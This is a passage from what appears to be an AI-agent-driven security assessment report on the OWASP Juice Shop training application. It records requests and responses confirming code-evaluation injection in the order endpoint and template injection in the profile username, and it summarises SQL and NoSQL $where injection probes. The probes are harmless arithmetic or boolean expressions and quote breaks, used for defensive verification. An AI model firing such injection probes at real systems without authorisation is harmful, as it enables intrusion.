Test agent: known name (Number) succeeds
Verifier's observation: evaluated without error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrff9e4b9bd","orderLinesData":"1+(Number)"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff9e4b9bd","orderNo":"d35c59bb2fa37d05815f1867ff9c135a","paymentDue":"2027-01-04T18:21:36.325Z"}
```

**Attack · step 39** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: repeat unknown name #1
Verifier's observation: evaluation failed
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrff9e4b9bd","orderLinesData":"1+(vrf06b6eb3e8b)"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

<title>/juice-shop/node_modules/notevil/index.js:380</title>
```

**Control · step 40** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
Test agent: repeat known name undefined
Verifier's observation: evaluated without error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrff9e4b9bd","orderLinesData":"1+(undefined)"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff9e4b9bd","orderNo":"d35c59bb2fa37d05815f1867ff9c135a","paymentDue":"2027-01-04T18:21:36.725Z"}
```

**Attack · step 41** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: repeat unknown name #2
Verifier's observation: evaluation failed
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrff9e4b9bd","orderLinesData":"1+(vrfe57d28671a)"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

<title>/juice-shop/node_modules/notevil/index.js:380</title>
```

**Control · step 42** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
Test agent: repeat known name Number
Verifier's observation: evaluated without error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrff9e4b9bd","orderLinesData":"1+(Number)"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff9e4b9bd","orderNo":"ed7373be123a1e850b8b77ff005d02eb","paymentDue":"2027-01-04T18:21:37.125Z"}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/b2b/v2/orders` as code.
- **Test** — Recorded 34 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions, unknown and known names.
- **Result** — Fresh unknown names in the declared input raised an evaluation error that names the language knows did not.
- **Verdict** — 🟠 **Verified without exploit.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /b2b/v2/orders
Responses  baseline 200, 106 B; crafted 500 · 200, 106 B · 200

the agent said: "orderLinesData is evaluated by notevil but the computed result is never returned in the response; test whether a reference to an unknown vs known global name distinguishes evaluation (code runs) even though its numeric result is not observable."
verdict not accepted: proof step 1 is not an answered http_request; the answered requests are steps 3-18, 21-30
verdict not accepted: proof must be collected after the declared plan (VER-011): step 3 precedes the plan in step 20 and must be repeated
```

</details>

Cross-run key `routes/b2border.ts|code-eval` · files: `evidence/T-049-exchanges.json`, `evidence/T-049-poc.har`, `evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-1.png`, `evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-2.png` · [test details](#details-t-049)

### Template injection

<a id="t-035"></a>
#### 🟥 T-035 · Input compiled as template source — routes/userProfile.ts:90

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report | Evidence review |
| --- | --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-1336 · injection | not-reviewed | 2026-12-21 18:24 UTC | [F-035](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-035) | 1 open evidence issue |

**What the test showed:** Template injection through username, because the answer holds the result of an expression sent in username.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
- ✓ **All steps:** baseline input, steps 40, 50: 302; baseline input, read with /profile, steps 41, 51: 200; true condition, steps 42, 46, 52, 56: 302, the same answer; true condition, read with /profile, steps 43, 47, 53, 57: its result returned; false condition, steps 44, 48, 54, 58: 302, the same answer; false condition, read with /profile, steps 45, 49, 55, 59: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 5 | `POST /profile` | account-1 | 302, 30 bytes |
| 6 | `GET /profile` | account-1 | 200, 5126 bytes |
| 7 | `POST /profile` | account-1 | 302, 30 bytes |
| 8 | `GET /profile` | account-1 | 200, 5124 bytes |
| 9 | `POST /profile` | account-1 | 302, 30 bytes |
| 10 | `GET /profile` | account-1 | 200, 5126 bytes |
| 11 | `POST /profile` | account-1 | 302, 30 bytes |
| 12 | `GET /profile` | account-1 | 200, 5124 bytes |
| 13 | `POST /profile` | account-1 | 302, 30 bytes |
| 14 | `GET /profile` | account-1 | 200, 5129 bytes |
| 15 | `POST /profile` | account-1 | 302, 30 bytes |
| 16 | `GET /profile` | account-1 | 200, 5127 bytes |
| 17 | `POST /profile` | account-1 | 302, 30 bytes |
| 18 | `GET /profile` | account-1 | 500, 1044 bytes |
| 19 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 37 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-035-input-compiled-as-template-source-http-1.png](evidence/T-035-input-compiled-as-template-source-http-1.png)

![Evidence image evidence/T-035-input-compiled-as-template-source-http-2.png](evidence/T-035-input-compiled-as-template-source-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-035-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 46, 47, 48, 49, 50, 51, 52, 53, 54, 55, 56, 57, 58, 59.

```text
Test agent's account: The username field is passed through JavaScript eval() before being rendered into the profile page. Submitting username=vrf27fa741e#{8135*7512} causes the server to compute 61110120 and reflect that product in the page, while username=vrf27fa741e#{8135+7512} reflects the sum 15647, proving server-side code evaluation of attacker-controlled input.
```

**Normal request · step 40** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Baseline: set username to literal marker string
```

```http
POST /profile HTTP/1.1

username=user_vrf27fa741e

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Normal request · step 41** · `GET /profile` as account-1 → 200, 5122 bytes

```text
Test agent: Baseline read-back shows unmodified literal username
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title>
```

**Attack · step 42** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Submit username containing eval expression 8135*7512
```

```http
POST /profile HTTP/1.1

username=vrf27fa741e#{8135*7512}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 43** · `GET /profile` as account-1 → 200, 5132 bytes

```text
Test agent: Read-back shows computed product 61110120, not the literal expression
Verifier's observation: its result returned
⟦\vrf27fa741e61110120⟧: server computed and reflected 8135*7512
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦\vrf27fa741e61110120⟧</p>
```

**Control · step 44** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Submit username with different expression 8135+7512 (sum)
```

```http
POST /profile HTTP/1.1

username=vrf27fa741e#{8135+7512}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 45** · `GET /profile` as account-1 → 200, 5129 bytes

```text
Test agent: Read-back shows computed sum 15647, confirming live evaluation varies with input
Verifier's observation: its result returned
⟦\vrf27fa741e15647⟧: server computed and reflected 8135+7512
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦\vrf27fa741e15647⟧</p>
```

**Normal request · step 50** (baseline input) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=user_vrf27fa741e⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Normal request · step 51** (baseline input, read with /profile) · `GET /profile` as account-1 → 200, 5122 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=utf-8

⟦<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title><meta charset="utf-8"><meta name="description" content=""><meta name="keywords" content=""><meta name="viewport" content="width=device-width, initial-scale=1.0"><link rel="icon" type="image/x-icon"⟧ href="./assets/public/favicon_js.ico"><link rel="stylesheet" href="/vendor/beercss/beer.min.css"><link rel="stylesheet" href="/vendor/material-icons/material-icons.css"><link rel="stylesheet" href="./assets/public/css/roboto.css" type="text/css"><link rel="stylesheet" href="./assets/public/css/userProfile.css" type="text/css"><script type="module" src="/vendor/beercss/beer.min.js"></script><style>body { background: #303030 !important; color: #FFFFFF !important; }
article { background: #3e3e3e !important; }
button.fill { background-color: #4f6f7a !important; color: #FFFFFF !important; }
.profile-field label { color: #FFFFFF !important; font-size: 13px !important; display: block !important; margin-bottom: 4px; }
.profile-field
[…] excerpt; full record in HAR
```

**Attack · step 46** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrf27fa741e#{8135*7513}
input, decoded: username=vrf27fa741e#{8135*7513}
Compared with the normal request in step 40: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrf27fa741e%23%7B8135%2A7513%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 47** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5132 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 41: same status 200; the answer differs (5122 → 5132 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrf27fa741e⟦61118255⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 48** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrf27fa741e#{8135+7513}
input, decoded: username=vrf27fa741e#{8135+7513}
Compared with the normal request in step 40: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrf27fa741e%23%7B8135%2B7513%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 49** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5129 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 41: same status 200; the answer differs (5122 → 5129 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrf27fa741e⟦15648⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" met
[…] excerpt; full record in HAR
```

**Attack · step 52** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrf27fa741e#{8135*7512}
input, decoded: username=vrf27fa741e#{8135*7512}
Compared with the normal request in step 40: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrf27fa741e%23%7B8135%2A7512%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 53** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5132 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 41: same status 200; the answer differs (5122 → 5132 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrf27fa741e⟦61110120⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 54** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrf27fa741e#{8135+7512}
input, decoded: username=vrf27fa741e#{8135+7512}
Compared with the normal request in step 40: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrf27fa741e%23%7B8135%2B7512%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 55** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5129 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 41: same status 200; the answer differs (5122 → 5129 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrf27fa741e⟦15647⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" met
[…] excerpt; full record in HAR
```

**Attack · step 56** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrf27fa741e#{8135*7513}
input, decoded: username=vrf27fa741e#{8135*7513}
Compared with the normal request in step 40: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrf27fa741e%23%7B8135%2A7513%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 57** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5132 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 41: same status 200; the answer differs (5122 → 5132 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrf27fa741e⟦61118255⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 58** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrf27fa741e#{8135+7513}
input, decoded: username=vrf27fa741e#{8135+7513}
Compared with the normal request in step 40: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrf27fa741e%23%7B8135%2B7513%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 59** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5129 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 41: same status 200; the answer differs (5122 → 5129 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrf27fa741e⟦15648⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" met
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5122 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5132 B · 200, 5129 B

the agent said: "Username field is eval()'d server-side when rendering /profile template (routes/userProfile.ts:90), so a crafted username like #{expr} executes arbitrary JS and the computed result is reflected back, proving code-evaluation injection."
```

</details>

Cross-run key `routes/userprofile.ts|CWE-1336` · files: `evidence/T-035-exchanges.json`, `evidence/T-035-poc.har`, `evidence/T-035-input-compiled-as-template-source-http-1.png`, `evidence/T-035-input-compiled-as-template-source-http-2.png` · [test details](#details-t-035)

## Appendix: test details

The test agent's plan and own words and the evidence review, per finding. They are not proof: a verdict rests only on the steps the Verifier checked.

<a id="details-t-007"></a>
<details>
<summary>T-007 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/products/search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 18
  path: /rest/products/search
  hypothesis: q is concatenated unescaped into a LIKE clause; a UNION SELECT with matching column count returns
    a marker proving a SQL injection read primitive.
- step: 22
  path: /rest/products/search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Other observations** (not verified)

```text
Experiment without proof: the controls stopped at step 20, where control 'true #1' got an engine error that is not a column-count error, so another column count cannot help and the remaining ones were not tried
Experiment proof held: steps 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

</details>
<details>
<summary>T-007 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 5
  path: /rest/products/search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 19
  path: /rest/products/search
  hypothesis: q is concatenated unescaped into a LIKE clause inside parentheses; a payload closing the quote and
    parens lets UNION SELECT inject a marker row into the returned Products JSON.
- step: 23
  path: /rest/products/search
  hypothesis: q is concatenated unescaped into a LIKE clause inside parentheses; a payload closing the quote and
    parens lets UNION SELECT inject a marker row into the returned Products JSON.
- step: 27
  path: /rest/products/search
  hypothesis: q is concatenated unescaped into a LIKE clause inside parentheses; a payload closing the quote and
    parens lets UNION SELECT inject a marker row into the returned Products JSON.
```

**Test agent's explanation** (not proof)

```text
The control-character probe on the q parameter showed a clean split: an unbalanced single quote consistently produced a 500 SQL engine error while the balanced/escaped counterpart and other quote characters returned 200, repeated twice, demonstrating that q is concatenated unescaped into the raw SQL query at routes/search.ts:23 and can break query structure — the defining behavioral proof of SQL injection for this finding.
```

**Other observations** (not verified)

```text
UNION SELECT marker extraction attempts (steps 19-30) failed to find a matching column count (tried 9, 10, 11) against the Products table schema, so the full data-exfiltration chain via UNION was not demonstrated, though the underlying injection primitive is proven by the engine-error control split.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-007: evidence review</summary>

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-007-ceaec333adb60704-sql-injection-in-product-search-query-http-2.png`, `evidence/T-007-ceaec333adb60704-sql-injection-in-product-search-query-http-3.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-006"></a>
<details>
<summary>T-006 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/user/login
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Test agent's explanation** (not proof)

```text
The Verifier's control-character probe on the email field of POST /rest/user/login showed that a single quote consistently triggers a backend SQL engine error (steps 3 and 9), while its balanced counterpart (doubled quote) does not (steps 4 and 10), and this held across repeated trials. This matches the evidenced source at routes/login.ts:34, where req.body.email is interpolated unescaped into a raw SQL string literal. The double-quote and backtick controls (which are not SQL string delimiters in this dialect) showed no such break/balance distinction, confirming the break is specific to the single-quote SQL literal terminator, proving unsanitized SQL injection in the login query.
```

**Other observations** (not verified)

```text
Double-quote and backtick breaks did not differ from their balanced counterparts, consistent with the backend SQL dialect only treating single quotes as string delimiters.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-006 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-006: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Evidence text and layout checks passed; no screenshot shown to the model (no screenshot was cleared: its page text held a credential value or marker-file content, or could not be read).
```

</details>

<a id="details-t-033"></a>
<details>
<summary>T-033 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/products/:id/reviews
  hypothesis: The id parameter is concatenated unescaped into a $where JS predicate; appending a true/false JS tail
    changes whether reviews for product 1 are returned, proving injection control over query logic.
- step: 11
  path: /rest/products/:id/reviews
  hypothesis: The id parameter is concatenated unescaped into a $where JS predicate 'this.product == ' + id; a JS
    predicate injected after a boolean operator controls query truth value, proving $where injection.
```

**Test agent's explanation** (not proof)

```text
The id parameter in GET /rest/products/:id/reviews is concatenated unescaped into a $where JS predicate ('this.product == ' + id). Injecting a trailing boolean JS predicate after '1&&' reliably flips the returned reviews container between full results (true) and empty (false), reproduced across two independent true/false predicate pairs and twice each, confirming attacker control over the executed JavaScript expression.
```

**Other observations** (not verified)

```text
Confirms $where injection via boolean predicate control; DoS via sleep() not separately tested but consistent with source review.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-033 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-033: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-034"></a>
<details>
<summary>T-034: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 7
  path: /rest/track-order/:id
  hypothesis: The :id parameter is concatenated unescaped into a MongoDB $where JS predicate, letting an injected
    predicate keep/suppress the baseline's own record (CWE-943).
```

**Test agent's explanation** (not proof)

```text
Source confirms req.params.id is truncated and concatenated unescaped into a MongoDB $where predicate (routes/trackOrder.ts:18), a textbook CWE-943 sink. However, behavioural proof requires an existing order record to split into true/false classes. The test account has no orders (order-history returned an empty array, step 20), and when no document matches the $where predicate the route falls back to echoing the submitted id string itself (result.data[0] = { orderId: id }). This echo behavior made every control response (true and false) identical in shape/length (106 bytes) and distinct from baseline only because of the injected string's length, not because the predicate matched a different record. No field or count was observed that differs between true and false controls independent of mere input-echo, so the boolean-injection proof could not be established with the available identities/data.
```

**Other observations** (not verified)

```text
Prerequisite read: GET /rest/track-order/testorder123, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/order-history, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: the selected text is part of a sent value, so its presence may be an echo
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 20 (observed). account-1 has no orders in order-history, so no baseline record exists to split into true/false classes via the $where predicate.
QA interpretation from review 1. Step 9 (open). True-predicate control returns the same echoed-input shape as the false-predicate control (both 106 bytes, differing only by injected string length), so no field/count differs independent of input echo.
QA interpretation from review 1. Step 18 (open). experiment tool flagged the selected text as possibly an echo of the sent value rather than evidence of predicate evaluation, and no second declared context (e.g., numeric vs quoted) was run to meet the negative-verdict citation requirement.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-062"></a>
<details>
<summary>T-062: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/products/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 6
  path: /rest/products/reviews
  hypothesis: Injecting a NoSQL operator object as req.body.id in PATCH /rest/products/reviews bypasses ownership
